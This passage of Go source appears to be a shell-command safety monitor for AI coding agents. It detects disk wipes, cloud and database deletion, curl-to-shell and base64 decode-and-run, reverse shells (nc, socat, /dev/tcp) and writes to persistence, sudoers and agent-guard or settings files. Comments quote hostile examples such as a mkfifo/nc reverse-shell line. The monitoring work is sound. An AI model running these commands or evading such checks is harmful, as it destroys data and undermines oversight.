				v = a[i]
			}
		}
		switch name {
		case "-C":
			if v != "" {
				dir = shell.Join(dir, v)
			}
		case "--work-tree":
			tree = v
		case "-c":
			if k, set, _ := strings.Cut(v, "="); strings.EqualFold(k, "core.worktree") {
				setting = set
			}
		}
	}
	if i >= len(a) || a[i] != "clean" {
		return false
	}
	// Git takes a long option that is cut short.
	short := func(t, long string) bool { return len(t) > 2 && strings.HasPrefix(long, t) }
	var paths []string
	dry := false
	for i++; i < len(a); i++ {
		t := a[i]
		switch {
		case t == "--" || t == "--end-of-options":
			paths = append(paths, a[i+1:]...)
			i = len(a)
		case t == shell.XArgs:
		case short(t, "--dry-run"):
			dry = true
		case len(t) > 4 && short(t, "--no-dry-run"):
			dry = false
		case short(t, "--exclude"):
			i++
		case strings.HasPrefix(t, "--"):
		case len(t) > 1 && t[0] == '-':
			flags, pattern, e := strings.Cut(t[1:], "e")
			dry = dry || strings.Contains(flags, "n")
			if e && pattern == "" {
				i++
			}
		default:
			paths = append(paths, t)
		}
	}
	if dry {
		return false
	}
	// Without a path git cleans the folder it is in, or the whole work tree if
	// it is outside of that. The tree counts in both cases.
	dir = cmp.Or(dir, ".")
	top := dir
	if t := cmp.Or(tree, setting); t != "" {
		top = shell.Join(dir, t)
	}
	whole := guarded(top) || setting != "" && guarded(shell.Join(dir, setting))
	if !whole && guarded(dir) {
		d, _ := normal(dir, "", j.cwd)
		t, _ := normal(top, "", j.cwd)
		whole = tree == "" || strings.HasPrefix(d, strings.TrimSuffix(t, "/")+"/")
	}
	kept := len(paths) > 0
	for _, p := range paths {
		at := dir
		if r, ok := strings.CutPrefix(p, ":("); ok {
			magic, rest, _ := strings.Cut(r, ")")
			if strings.Contains(magic, "exclude") {
				continue
			}
			if p = rest; strings.Contains(magic, "top") {
				at = top
			}
		} else if r, ok := strings.CutPrefix(p, ":"); ok {
			if strings.HasPrefix(r, "!") || strings.HasPrefix(r, "^") {
				continue
			}
			if p = strings.TrimPrefix(r, "/"); p != r || p == "" {
				at = top
			}
		}
		kept = false
		if n := strings.IndexAny(p, "*?["); n >= 0 {
			n = strings.LastIndex(p[:n], "/") + 1
			if !reEverything.MatchString(p[n:]) {
				continue
			}
			p = p[:n]
		}
		if guarded(shell.Join(at, cmp.Or(p, "."))) {
			return true
		}
	}
	return whole && (len(paths) == 0 || kept) // nothing named, or only what to keep
}

// printers only show their arguments.
var printers = []string{"echo", "printf", "print", "logger"}

// ownRm reports whether the rm at Args[i] is a subcommand of another
// program: `git rm -r --cached .` and `docker rm` delete no files here.
func ownRm(c *shell.Command, i int) bool {
	switch c.Name() {
	case "aws", "gsutil", "rclone":
		return true
	case "git", "docker", "podman", "npm", "pnpm", "yarn", "bun", "hg", "svn", "conda", "brew", "kubectl", "gcloud", "helm":
		return i == 1 || i == 2 && c.Args[1].Text != "run" && c.Args[1].Text != "exec"
	}
	return false
}

// findRoots returns find's starting points.
func findRoots(c *shell.Command) []shell.Word {
	var out []shell.Word
	for _, a := range c.Args[1:] {
		if strings.HasPrefix(a.Text, "-") || a.Text == "(" || a.Text == "!" {
			if len(out) > 0 {
				break
			}
			continue
		}
		out = append(out, a)
	}
	if len(out) == 0 {
		out = []shell.Word{{Text: "."}}
	}
	return out
}

// narrowed reports whether find selects by name, age or the like, which
// makes `find . -name '*.pyc' -delete` ordinary housekeeping.
func narrowed(c *shell.Command) bool {
	for i, a := range c.Args {
		switch a.Text {
		case "-name", "-iname", "-path", "-ipath", "-regex", "-iregex", "-wholename":
			if i+1 < len(c.Args) && strings.Trim(c.Args[i+1].Text, "*./") != "" {
				return true
			}
		case "-mtime", "-mmin", "-atime", "-ctime", "-empty", "-size", "-newer":
			return true
		}
	}
	return false
}

// ---- disks ----

var reDiskDev = regexp.MustCompile(`^/dev/(?:sd|nvme|r?disk|hd|vd|xvd|mmcblk|mapper/|dm-|md\d|block/|(?:s|n|nv|nvm|h|v|x|xv|m|mm|mmc|d|di|dis|dm|r|rd|rdi|rdis)[*?\[]|\{(?:[^}]*,)?(?:sd|nvme|r?disk|hd|vd|mmcblk|dm-))`)

// reDiskName is the same for a whole name, without the letters that an
// ordinary file (sda.txt, disks.md) may start with.
var reDiskName = regexp.MustCompile(`^/dev/(?:(?:sd|hd|vd|xvd)[a-z]{1,2}\d*$|(?:nvme|mmcblk|dm-|md)\d[\dnp]*$|r?disk\d[\ds]*$|(?:disk|mapper|block)/|[a-z]*[*?\[{])`)

// device is p as the system reads it: //dev/sda, /./dev/sda and sda after
// cd /dev are all /dev/sda.
func (j *judge) device(p string) string {
	p, _ = normal(p, j.c.Dir, j.cwd)
	return p
}

// isDisk reports a word that names a whole disk or a part of one. A pattern
// (/dev/s?a) may do so.
func (j *judge) isDisk(p string) bool {
	d := j.device(p)
	if !strings.HasPrefix(p, "/") && !strings.HasPrefix(p, "~") {
		// After a cd, which may have ended by now: ( ), popd, a pipe.
		return reDiskDev.MatchString(d) && reDiskName.MatchString(d) && (!strings.HasPrefix(j.device("."), "/dev/") || strings.Contains(p, "..") && strings.Count(d, "/") == 2)
	}
	return strings.Contains(p, "/dev/") && reDiskDev.MatchString(p) || reDiskDev.MatchString(d)
}

// makesOn reports a word below /dev that mke2fs or mkswap would write to.
// Swap in memory (zram) and files that pose as disks (loop) are fine.
func (j *judge) makesOn(p string) bool {
	d := j.device(p)
	if !strings.HasPrefix(p, "/") || strings.ContainsAny(d, "$`") { // often /dev/$(zramctl -f)
		return j.isDisk(p)
	}
	return strings.HasPrefix(d, "/dev/") && !slices.ContainsFunc([]string{"/dev/zram", "/dev/loop", "/dev/ram", "/dev/shm/", "/dev/null"}, func(x string) bool { return strings.HasPrefix(d, x) })
}

// triesOnly reports a flag with which mke2fs or sfdisk only shows something
// and writes nothing. After an option that takes a value, one of the letters
// in values, the same word is that value: mke2fs -L -n names the disk "-n".
func triesOnly(c *shell.Command, flag *regexp.Regexp, values string) bool {
	for i, a := range c.Args[1:] {
		if a.Text == "--" {
			return false
		}
		if !flag.MatchString(a.Text) {
			continue
		}
		before := c.Args[i].Text
		if i == 0 || !strings.HasPrefix(before, "-") || flag.MatchString(before) || strings.HasPrefix(before, "--") && !reTakesValue.MatchString(before) || !strings.HasPrefix(before, "--") && strings.IndexByte(values, before[len(before)-1]) < 0 {
			return true
		}
	}
	return false
}

var (
	// Long options of sfdisk with a value in the next word, also cut short.
	reTakesValue  = regexp.MustCompile(`^--(?:wi|la|partn|o|backup-f|se|u|m|i)[a-z-]*$`)
	reMke2fsShows = regexp.MustCompile(`^-[cDFjnqSv]*n[cDFjnqSv]*[bCdeEgGiIJLmMNoOrRtTU]?$`)
	reSfdiskShows = regexp.MustCompile(`^(?:-[qf]*[dFJVsngGTlhvAr][qfu]*|--(?:list|help|version|activate|reorder|backup-pt-sectors|list-free|list-types|dump|json|verify|show-size|show-geometry|show-pt-geometry|no-act|part-uuid|part-type|part-label|part-attrs|disk-id))$`)
)

func (j *judge) disk() {
	c := j.c
	for _, r := range c.Redirs {
		if strings.Contains(r.Op, ">") && !copiesStream(r) && j.isDisk(r.Target.Text) {
			j.f.add(BashDiskWipe)
		}
	}
	name := c.Name()
	disk := slices.ContainsFunc(operands(c), func(w shell.Word) bool { return j.isDisk(w.Text) })
	hit := false
	switch {
	case name == "mkfs" || strings.HasPrefix(name, "mkfs.") || strings.HasPrefix(name, "newfs"):
		hit = true
	case name == "dd":
		hit = slices.ContainsFunc(c.Args[1:], func(a shell.Word) bool {
			of, ok := strings.CutPrefix(a.Text, "of=")
			p := j.device(of)
			// Both spellings: a .. after a link in /dev leads elsewhere.
			for _, d := range []string{of, p} {
				if ok && strings.HasPrefix(d, "/dev/") && !slices.Contains([]string{"/dev/null", "/dev/stdout", "/dev/stderr"}, d) && (strings.HasPrefix(of, "/") || j.isDisk(of)) {
					return true
				}
			}
			return ok && j.isDisk(of)
		})
	case name == "mke2fs" || name == "mkswap": // often given a file; mke2fs -n only shows what it would do
		hit = slices.ContainsFunc(operands(c), func(w shell.Word) bool { return j.makesOn(w.Text) }) && !(name == "mke2fs" && triesOnly(c, reMke2fsShows, "bCdeEgGiIJlLmMNoOrRstTUz"))
	case name == "sfdisk" && !triesOnly(c, reSfdiskShows, "NOowWXYubL"):
		hit = disk // it writes the table that it reads
	case name == "diskutil" && len(c.Args) > 2 && strings.EqualFold(c.Args[1].Text, "secureErase") && strings.EqualFold(c.Args[2].Text, "freespace"): // leaves every file in place
	case name == "diskutil":
		for _, a := range c.Args[1:] {
			switch strings.ToLower(a.Text) {
			case "erasedisk", "erasevolume", "reformat", "partitiondisk", "secureerase", "zerodisk", "randomdisk", "deletecontainer", "deletevolume":
				hit = true
			}
		}
	case name == "wipefs":
		hit = shortFlag(c, "a") || c.Has("--all")
	case name == "sgdisk":
		hit = shortFlag(c, "Zo") || c.Has("--zap-all", "--clear")
	case name == "parted" || name == "sfdisk" || name == "fdisk":
		hit = c.Has("mklabel", "mktable", "--delete", "rm") && disk
	case name == "blkdiscard" || name == "badblocks" && shortFlag(c, "w"):
		hit = true
	case name == "cryptsetup":
		hit = c.Has("luksFormat", "luksErase", "erase")
	case name == "shred" || name == "tee":
		hit = disk
	case name == "cp" || name == "mv" || name == "install":
		hit = slices.ContainsFunc(j.written(), func(w shell.Word) bool { return j.isDisk(w.Text) }) // cp sda /dev, too
		if ops := operands(c); len(ops) > 1 && name == "cp" {                                       // cp -- -t /dev/sda
			hit = hit || j.isDisk(ops[len(ops)-1].Text)
		}
	case name == "format" || name == "format.com":
		hit = len(c.Args) > 1 && reDrive.MatchString(c.Args[1].Text)
	case name == "format-volume" || name == "clear-disk":
		hit = true
	}
	if hit {
		j.f.add(BashDiskWipe)
	}
}

// ---- infrastructure and data ----

var reDropSQL = regexp.MustCompile(`(?i)\bdrop\s+(?:database|schema)\b|\btruncate\s+table\b|\bdrop\s+table\b`)

func (j *judge) infra() {
	c := started(j.c)
	t := " " + c.Text() + " "
	has := func(subs ...string) bool {
		for _, s := range subs {
			if !strings.Contains(t, " "+s+" ") {
				return false
			}
		}
		return true
	}
	hit := false
	switch c.Name() {
	case "terraform", "tofu", "pulumi", "cdk", "terragrunt":
		hit = c.Has("destroy") || c.Has("-destroy") && !onlyPlans(c)
	case "kubectl", "oc":
		hit = c.Has("delete") && (c.Has("ns", "namespace", "namespaces", "--all", "-A", "pv", "pvc", "crd") || hasPrefix(c, "ns/", "namespace/"))
	case "helm":
		ws, unsure := verbWords(c) // not helm get values web -n un
		hit = slices.ContainsFunc([]string{"uninstall", "delete", "del", "un"}, func(v string) bool {
			return startsWith(ws, unsure, []string{v}, false) || startsWith(ws, unsure, []string{"secrets", v}, false)
		})
	case "aws":
		hit = has("s3 rb") || c.Has("rm") && c.Has("s3") && c.Has("--recursive") || c.Has("delete-bucket", "delete-stack", "delete-db-instance",
			"delete-db-cluster", "terminate-instances", "delete-table", "delete-user", "schedule-key-deletion", "delete-trail", "stop-logging")
	case "gcloud", "az", "oci", "doctl", "flyctl", "fly", "heroku":
		hit = c.Has("delete", "destroy", "apps:destroy", "terminate", "pg:reset")
	case "gsutil":
		hit = c.Has("rb") || c.Has("rm") && shortFlag(c, "rR")
	case "gh":
		hit = has("repo delete") || has("release delete") || c.Has("-X") && c.Has("DELETE") || c.Has("--method") && c.Has("DELETE") || c.Has("-XDELETE")
	case "docker", "podman":
		hit = c.Has("prune") && (c.Has("--volumes") || has("volume prune")) || has("volume rm") || c.Has("down") && c.Has("-v", "--volumes")
	case "docker-compose":
		hit = c.Has("down") && c.Has("-v", "--volumes")
	case "dropdb", "vssadmin", "wbadmin":
		hit = c.Name() == "dropdb" || c.Has("delete", "Delete")
	case "tmutil":
		hit = c.Has("delete", "deletelocalsnapshots", "disable")
	case "zfs", "zpool", "lvremove", "vgremove":
		hit = c.Has("destroy") || strings.HasSuffix(c.Name(), "remove")
	case "redis-cli":
		hit = strings.Contains(strings.ToLower(t), "flushall") || strings.Contains(strings.ToLower(t), "flushdb")
	case "psql", "mysql", "mariadb", "sqlite3", "sqlcmd", "clickhouse-client", "mongosh", "mongo":
		hit = reDropSQL.MatchString(t) || reDropSQL.MatchString(c.Heredoc) || strings.Contains(t, "dropDatabase") ||
			j.feeds(func(p *shell.Command) bool { return reDropSQL.MatchString(p.Text()) })
	case "npm", "pnpm", "yarn":
		hit = c.Has("unpublish")
	}
	if hit {
		j.f.add(BashDataLoss)
	}
}

// ---- code from elsewhere ----

func isDownload(c *shell.Command) bool {
	switch c.Name() {
	case "curl", "wget", "fetch", "http", "https", "aria2c", "iwr", "irm", "invoke-webrequest", "invoke-restmethod":
		return true
	}
	return false
}

func isDecoder(c *shell.Command) bool {
	switch c.Name() {
	case "base64", "gbase64", "base32":
		return shortFlag(c, "dD") || c.Has("--decode")
	case "xxd":
		return shortFlag(c, "r")
	case "openssl":
		return c.Has("-d")
	case "uudecode", "b64decode":
		return true
	case "tr":
		return c.Has("A-Za-z", "a-zA-Z", "[A-Za-z]")
	case "rev":
		return true
	}
	return false
}

// interpreters run their standard input when given no script or -c/-e code.
var interpreters = []string{"python", "python2", "python3", "node", "deno", "bun", "perl", "ruby", "php", "osascript", "pwsh", "powershell", "iex", "invoke-expression", "nodejs", "tsx", "ts-node", "pypy", "pypy3", "jsc"}

func isInterpreter(name string) bool {
	return slices.Contains(interpreters, name) || strings.HasPrefix(name, "python3.")
}

// runsInput reports whether c executes what it is given on standard input.
func runsInput(c *shell.Command) bool {
	if c.RunsStdin() && c.Name() != "ssh" {
		return true
	}
	if !isInterpreter(c.Name()) {
		return false
	}
	return len(c.Args) == 1 || c.Args[1].Text == "-"
}

func (j *judge) runsUnknownCode() {
	c := j.c
	if runsInput(c) {
		if anyCmd(j.before(), isDownload) {
			j.f.addFound(BashPipeToShell, KindCommand, hideIn(j.pipeline(), j.pipes[j.c.Pipe]))
		}
		if anyCmd(j.before(), isDecoder) {
			j.f.addFound(BashObfuscated, KindCommand, hideIn(j.pipeline(), j.pipes[j.c.Pipe]))
		}
	}
	// sh -c "$(curl ...)", eval "$(curl ...)", bash <(curl ...), . <(curl ...)
	name := c.Name()
	if name == "eval" || name == "source" || name == "." || shell.IsShell(name) || isInterpreter(name) {
		for _, s := range c.Subs {
			if anyCmd(j.pipes[s], isDownload) {
				j.f.add(BashPipeToShell)
			}
			if anyCmd(j.pipes[s], isDecoder) {
				j.f.add(BashObfuscated)
			}
		}
	}
	// $(echo ... | base64 -d) as the command itself.
	if len(c.Args) > 0 && strings.HasPrefix(c.Args[0].Text, "$(") {
		for _, s := range c.Subs {
			if anyCmd(j.pipes[s], isDecoder) {
				j.f.add(BashObfuscated)
			}
		}
	}
	if isInterpreter(name) {
		code := c.Text() + "\n" + c.Heredoc
		if reDecode.MatchString(code) && reExec.MatchString(code) {
			first := !slices.Contains(j.f.ids, BashObfuscated) || j.f.unrelated
			j.f.add(BashObfuscated)
			own, lang := inlineCode(c)
			j.f.unrelated = first && lang == "python" && reDecode.MatchString(own) && reExec.MatchString(own) && !pyRunsDecoded(own)
		}
		if name == "pwsh" || name == "powershell" {
			for _, a := range c.Args[1:] {
				if l := strings.ToLower(a.Text); l == "-enc" || l == "-e" || l == "-ec" || strings.HasPrefix(l, "-encodedc") {
					j.f.add(BashObfuscated)
				}
			}
		}
		if !j.script {
			j.codeText(c.Heredoc)
		}
	}
}

// downloadThenRun finds a file that one command downloads and a later one
// on the same line runs.
func downloadThenRun(f *bashFacts, cmds []shell.Command) {
	var files []string
	for i := range cmds {
		c := &cmds[i]
		if isDownload(c) {
			for k, a := range c.Args {
				t := a.Text
				switch {
				case (t == "-o" || t == "--output" || t == "--output-document" || t == "-O" && c.Name() == "wget" || strings.HasPrefix(t, "-") && !strings.HasPrefix(t, "--") && strings.HasSuffix(t, "o")) && k+1 < len(c.Args):
					files = append(files, path.Base(c.Args[k+1].Text))
				case strings.Contains(t, "://") && (c.Name() == "wget" || shortFlag(c, "O") || c.Has("--remote-name")):
					files = append(files, path.Base(t))
				}
			}
			for _, r := range c.Redirs {
				if strings.Contains(r.Op, ">") {
					files = append(files, path.Base(r.Target.Text))
				}
			}
			continue
		}
		if len(files) == 0 || len(c.Args) == 0 {
			continue
		}
		if ran := fileRun(c); ran != "" && slices.Contains(files, path.Base(ran)) && path.Base(ran) != "null" {
			f.addFound(BashDownloadRun, KindCommand, c.Text())
		}
	}
}

// fileRun is the file that c runs, as a program or as a script.
func fileRun(c *shell.Command) string {
	ran := c.Args[0].Text
	if n := c.Name(); shell.IsShell(n) || isInterpreter(n) || n == "source" || n == "." {
		if ops := operands(c); len(ops) > 0 {
			return ops[0].Text
		}
		return ""
	}
	if !strings.Contains(ran, "/") {
		return ""
	}
	return ran
}

// decodeThenRun is downloadThenRun for a file that a command decodes: nobody
// can see what is in it.
func decodeThenRun(f *bashFacts, cmds []shell.Command, pipes map[int][]*shell.Command, cwd string) {
	files := map[string]string{} // and the command that made it
	at := func(c *shell.Command, name string) string {
		return path.Clean(shell.Join(shell.Join(cwd, cmp.Or(c.Dir, ".")), name))
	}
	unnamed := "" // uudecode takes the name from its input
	for i := range cmds {
		c := &cmds[i]
		in := judge{f: f, c: c, pipes: pipes}
		if len(c.Args) > 0 && len(files) > 0 {
			by := ""
			for _, n := range runsFiles(&in) {
				by = cmp.Or(by, files[at(c, n)])
			}
			if by != "" {
				f.addFound(BashObfuscated, KindCommand, HideInCommand(by+"; "+c.Text()))
			}
			// What a copy of it holds is the same.
			if n := c.Name(); slices.Contains(textTools, n) || slices.Contains([]string{"cp", "mv", "ln", "install", "dd", "gunzip"}, n) {
				for _, o := range operands(c) {
					by := files[at(c, strings.TrimPrefix(o.Text, "if="))]
					if by == "" {
						continue
					}
					for _, w := range in.written() {
						files[at(c, w.Text)] = by
					}
					for _, w := range c.Args {
						if to, ok := strings.CutPrefix(w.Text, "of="); ok {
							files[at(c, to)] = by
						}
					}
					if n == "gunzip" {
						files[strings.TrimSuffix(at(c, o.Text), ".gz")] = by
					}
				}
			}
		}
		if unnamed != "" && len(c.Args) > 0 && len(fileRun(c)) > 0 {
			f.addFound(BashObfuscated, KindCommand, HideInCommand(unnamed+"; "+c.Text()))
		}
		if !anyCmd(pipes[c.Pipe], func(p *shell.Command) bool { return p.Stage <= c.Stage && decodesText(p) }) {
			continue
		}
		if c.Name() == "uudecode" && !c.Has("-o", "-p") {
			unnamed = c.Text()
		}
		to := in.written()
		if ops := operands(c); c.Name() == "xxd" && len(ops) > 1 { // xxd -r -p in out
			to = append(to, ops[len(ops)-1])
		}
		for k, a := range c.Args {
			if (a.Text == "-o" || a.Text == "--output" || a.Text == "-out") && k+1 < len(c.Args) && decodesText(c) {
				to = append(to, c.Args[k+1])
			}
		}
		for _, w := range to {
			if w.Text != "" && path.Base(w.Text) != "null" {
				files[at(c, w.Text)] = c.Text()
			}
		}
	}
}

// runsFiles are the files that c runs in the ways that people write: sh x,
// sh < x, cat x | sh, eval "$(cat x)", make -f x.
func runsFiles(j *judge) (out []string) {
	c, n := j.c, j.c.Name()
	if len(c.Args) > 1 { // only looks if the code can be read
		o := c.Args[1].Text
		if shell.IsShell(n) && o == "-n" || n == "node" && (o == "--check" || o == "-c") || n == "ruby" && o == "-c" || n == "php" && o == "-l" {
			return nil
		}
	}
	runs := shell.IsShell(n) || isInterpreter(n)
	switch {
	case isInterpreter(n):
		file, code := interpreterFile(c, family(n))
		if file == "run" && len(operands(c)) > 1 { // deno run x
			file = operands(c)[1].Text
		}
		if out = append(out, file); file != "" || code {
			runs = false
		}
	case shell.IsShell(n):
		for i := 1; i < len(c.Args); i++ {
			t := c.Args[i].Text
			if (t == "--rcfile" || t == "--init-file") && i+1 < len(c.Args) {
				out = append(out, c.Args[i+1].Text)
				i++
			} else if t == "-o" || t == "-O" || t == "+o" || t == "+O" {
				i++
			} else if !strings.HasPrefix(t, "-") && !strings.HasPrefix(t, "+") {
				out, runs = append(out, t), false
				break
			} else if strings.Contains(t, "c") && !strings.HasPrefix(t, "--") {
				runs = len(c.Subs) > 0
				break
			}
		}
	case n == "make" || n == "gmake":
		for i, a := range c.Args[:len(c.Args)-1] {
			if a.Text == "-f" {
				out = append(out, c.Args[i+1].Text)
			}
		}
		for _, a := range c.Args[1:] {
			if len(a.Text) > 2 && strings.HasPrefix(a.Text, "-f") {
				out = append(out, a.Text[2:])
			}
		}
		if !shortFlag(c, "f") {
			out = append(out, "Makefile", "makefile", "GNUmakefile")
		}
	default:
		out = append(out, fileRun(c))
		runs = n == "eval" || n == "source" || n == "."
	}
	if !runs {
		return out
	}
	for _, r := range c.Redirs {
		if r.Op == "<" {
			out = append(out, r.Target.Text)
		}
	}
	j.feeds(func(p *shell.Command) bool {
		if slices.Contains(textTools, p.Name()) {
			out = append(out, texts(operands(p))...)
		}
		for _, r := range p.Redirs {
			if r.Op == "<" {
				out = append(out, r.Target.Text)
			}
		}
		return false
	})
	return out
}

// decodesText leaves out what isDecoder counts for a pipe into a shell only:
// tr and rev change ordinary text all day, and openssl decrypts with a key.
func decodesText(c *shell.Command) bool {
	switch c.Name() {
	case "tr", "rev":
		return false
	case "openssl":
		return c.Has("base64", "-base64", "-a") && isDecoder(c)
	case "basenc":
		return c.Has("-d", "--decode")
	}
	if isInterpreter(c.Name()) { // python3 -m base64 -d
		return c.Has("-m") && c.Has("base64") && c.Has("-d")
	}
	return isDecoder(c)
}

// ---- reverse shells ----

func (j *judge) reverseShell() {
	c := j.c
	devTCP := slices.ContainsFunc(c.Redirs, func(r shell.Redir) bool {
		return strings.HasPrefix(r.Target.Text, "/dev/tcp/") || strings.HasPrefix(r.Target.Text, "/dev/udp/")
	})
	name := c.Name()
	hit := false
	switch {
	case devTCP:
		// `exec 5<>/dev/tcp/...` and `sh -i >& /dev/tcp/...`; a bare
		// `echo > /dev/tcp/db/5432` is a port check.
		hit = shell.IsShell(name) || name == "exec" || name == ""
		hit = hit && !loopbackTCP(c)
	case name == "nc" || name == "ncat" || name == "netcat":
		hit = shortFlag(c, "ec") || hasPrefix(c, "--exec", "--sh-exec") || runsShellAfter(j)
	case name == "socat":
		t := strings.ToLower(c.Text())
		hit = (strings.Contains(t, "exec:") || strings.Contains(t, "system:")) && (strings.Contains(t, "tcp") || strings.Contains(t, "openssl") || strings.Contains(t, "udp"))
	case isInterpreter(name):
		hit = codeRevShell(c.Text() + "\n" + c.Heredoc)
		if code, lang := codeGiven(c); !hit {
			_, hit = remoteShell(lang, code)
		}
	}
	if hit {
		j.f.add(BashReverseShell)
	}
}

func loopbackTCP(c *shell.Command) bool {
	for _, r := range c.Redirs {
		if p := strings.Split(r.Target.Text, "/"); len(p) > 3 && p[1] == "dev" && !isLoopback(p[3]) {
			return false
		}
	}
	return true
}

// runsShellAfter spots `mkfifo f; cat f | sh -i 2>&1 | nc host 1 > f`.
func runsShellAfter(j *judge) bool {
	return anyCmd(j.before(), func(p *shell.Command) bool { return shell.IsShell(p.Name()) })
}

// ---- changes to the machine ----

// writes lists the files c creates or changes, normalised.
func (j *judge) writes() []string {
	var out []string
	for _, w := range j.written() {
		p, _ := normal(w.Text, j.c.Dir, j.cwd)
		out = append(out, p)
	}
	return out
}

var reStream = regexp.MustCompile(`^(?:[0-9]+-?|-)$`)

// copiesStream reports a redirection such as 2>&1 or >&-, which copies or
// closes an open stream and writes no file. >&name does write a file, and a
// variable may hold a name by the time the command runs.
func copiesStream(r shell.Redir) bool {
	return r.Op == ">&" && r.Typed && reStream.MatchString(r.Target.Text)
}

// written lists the same files as the command spells them.
func (j *judge) written() []shell.Word {
	c := j.c
	var ws []shell.Word
	for _, r := range c.Redirs {
		if strings.Contains(r.Op, ">") && !copiesStream(r) {
			ws = append(ws, r.Target)
		}
	}
	if isDownload(c) {
		ws = append(ws, downloads(c)...)
	}
	if m := gitMove(c); m != nil {
		c = m
	}
	ops := operands(c)
	switch c.Name() {
	case "tee", "sponge", "truncate", "touch", "nano", "vim", "vi", "ed", "chattr", "patch":
		ws = append(ws, ops...)
	case "sed", "gsed", "perl":
		if shortFlag(c, "i") || hasPrefix(c, "--in-place") {
			ws = append(ws, ops...)
		}
	case "cp", "mv", "install", "ln", "rsync", "scp":
		if from, dst, folder := copyWords(c); folder {
			for _, o := range from {
				ws = append(ws, shell.Word{Text: dst + "/" + path.Base(o.Text)})
			}
		} else if len(ops) > 0 {
			dst := ops[len(ops)-1]
			ws = append(ws, dst)
			for _, o := range ops[:len(ops)-1] {
				ws = append(ws, shell.Word{Text: dst.Text + "/" + path.Base(o.Text)})
			}
			if c.Name() == "mv" {
				ws = append(ws, ops...)
			}
		}
	case "rm", "unlink", "shred", "chmod", "chown", "chflags":
		ws = append(ws, ops...)
	case "yq":
		if shortFlag(c, "i") || hasPrefix(c, "--inplace") {
			ws = append(ws, ops...)
		}
	case "sort":
		for i, a := range c.Args {
			if v := cmp.Or(cutPrefix(a.Text, "-o"), cutPrefix(a.Text, "--output=")); v != "" {
				ws = append(ws, shell.Word{Text: v})
			} else if (a.Text == "-o" || a.Text == "--output") && i+1 < len(c.Args) {
				ws = append(ws, c.Args[i+1])
			}
		}
	case "dd":
		for _, a := range c.Args {
			if f, ok := strings.CutPrefix(a.Text, "of="); ok {
				ws = append(ws, shell.Word{Text: f})
			}
		}
	}
	return ws
}

var (
	rePersistPath = regexp.MustCompile(`^~/\.(?:bashrc|bash_profile|bash_login|bash_logout|profile|zshrc|zshenv|zprofile|zlogin|zlogout|xprofile|xinitrc|config/fish/config\.fish|config/autostart/.*|config/systemd/user/.*|ssh/(?:rc|config|config\.d/.*|authorized_keys\d?))$` +
		`|^~/library/launchagents(?:/|$)|^/library/launch(?:agents|daemons)(?:/|$)|^/etc/(?:cron[^/]*(?:/|$)|systemd/system/|init\.d/|rc\.local|profile(?:\.d/|$)|bash\.bashrc|zshrc|zshenv|ld\.so\.preload|xdg/autostart/)|^/var/spool/cron|(?:^|/)\.git/hooks/[^/]*[^/.]$|(?:^|/)\.git/config$`)
	rePrivPath  = regexp.MustCompile(`^/etc/(?:sudoers(?:\.d(?:/|$)|$)|doas\.conf$|master\.passwd$|passwd$|shadow$|group$|gshadow$|pam\.d/|security/|ssh/sshd_config)|^/usr/local/etc/(?:sudoers|doas\.conf)`)
	reGuardPath = regexp.MustCompile(`^~/\.aiaiowe(?:/|$)|/managed-settings\.json$|/managed-settings\.d(?:/|$)|^/etc/claude-code(?:/|$)|^/library/application support/claudecode(?:/|$)|^/usr/local/bin/aiaiowe-|^/usr/local/libexec/aiaiowe(?:/|$)|uk\.aiaiowe\.[^/]*\.plist$|/aiaiowe-(?:sensor|kernel)[^/]*\.service$|^/etc/tetragon(?:/|$)`)
	// Claude Code first, then the hooks, MCP servers and settings of other
	// coding agents, which start commands in the same way.
	reAgentPath = regexp.MustCompile(`(?:^|/)\.claude/settings(?:\.local)?\.json$|^~/\.claude\.json$|(?:^|/)\.mcp\.json$` +
		`|(?:^|/)\.(?:cursor|codex|agents|windsurf)/hooks\.json$|(?:^|/)\.(?:cursor|vscode|github|kiro/settings)/mcp\.json$` +
		`|(?:^~/(?:\.config|library/application support|appdata/roaming|\.local/share|\.var/app/[^/]+/config)/[^/]+|/user-data|/\.[\w-]+-(?:server(?:-insiders)?|remote)/data)/user/(?:profiles/[^/]+/)?mcp\.json$|(?:^|/)\.agents/mcp_config\.json$|^~/\.gemini/(?:config|antigravity)/mcp_config\.json$` +
		`|^~/\.(?:codeium/windsurf(?:-next)?|config/devin)/mcp_config\.json$|^~/\.copilot/mcp-config\.json$` +
		`|(?:^|/)\.codex/config\.toml$|(?:^|/)\.gemini/(?:settings|config/hooks)\.json$` +
		`|(?:^|/)\.github/(?:hooks/[^/]+|copilot/settings(?:\.local)?)\.json$|(?:^|/)\.copilot/(?:hooks/[^/]+|settings)\.json$` +
		`|(?:^|/)\.kiro/hooks/[^/]+\.(?:hook|json|ya?ml)$|(?:^|/)\.grok/hooks/[^/]+\.json$|(?:^|/)\.devin/hooks\.v1\.json$|^~/\.config/devin/config\.json$` +
		`|(?:^|/)opencode\.jsonc?$|(?:^|/)\.opencode/plugins?/[^/]+\.[cm]?[jt]sx?$|^~/\.config/opencode/plugins?/[^/]+\.[cm]?[jt]sx?$`)
)

// Each pattern above needs one of its words. TestPathWordsAreNeeded checks
// that for every branch of the patterns.
var (
	guardPathWords   = []string{"aiaiowe", "managed-settings", "claude", "tetragon"}
	privPathWords    = []string{"/etc/"}
	persistPathWords = []string{"/"}
	agentPathWords   = []string{".json", ".toml", "opencode", "/hooks/"}
)

// pathRules checks a file about to be written, by a command or an edit tool.
func pathRules(p string) string {
	if id := pathRule(p); id != "" {
		return id
	}
	// In Cowork's shell ~/mnt/NAME is a folder of the computer, which may be
	// the home folder itself.
	if r, ok := strings.CutPrefix(p, "~/mnt/"); ok {
		if _, r, ok = strings.Cut(r, "/"); ok {
			return pathRule("~/" + r)
		}
	}
	return ""
}

func pathRule(p string) string {
	// The words first, because a command can name tens of thousands of files.
	switch {
	case hasAny(p, guardPathWords...) && reGuardPath.MatchString(p):
		return GuardTamper
	case hasAny(p, privPathWords...) && rePrivPath.MatchString(p):
		return HostPrivilege
	case hasAny(p, persistPathWords...) && rePersistPath.MatchString(p):
		return HostPersistence
	case hasAny(p, startPlaceWords...) && reStartPlace.MatchString(p):
		return HostPersistence
	case hasAny(p, agentPathWords...) && reAgentPath.MatchString(p):
		return GuardAgentSettings
	}
	return ""
}

// removed are the files that the command deletes or moves away.
func (j *judge) removed() map[string]bool {
	c := j.c
	if len(c.Args) == 0 || len(c.Assign) > 0 { // { ...; } > file, PATH=... rm
		return nil
	}
	if p := c.Args[0].Text; strings.Contains(p, "/") && path.Dir(p) != "/bin" && path.Dir(p) != "/usr/bin" {
		return nil // some other program with that name
	}
	ops := operands(c)
	switch c.Name() {
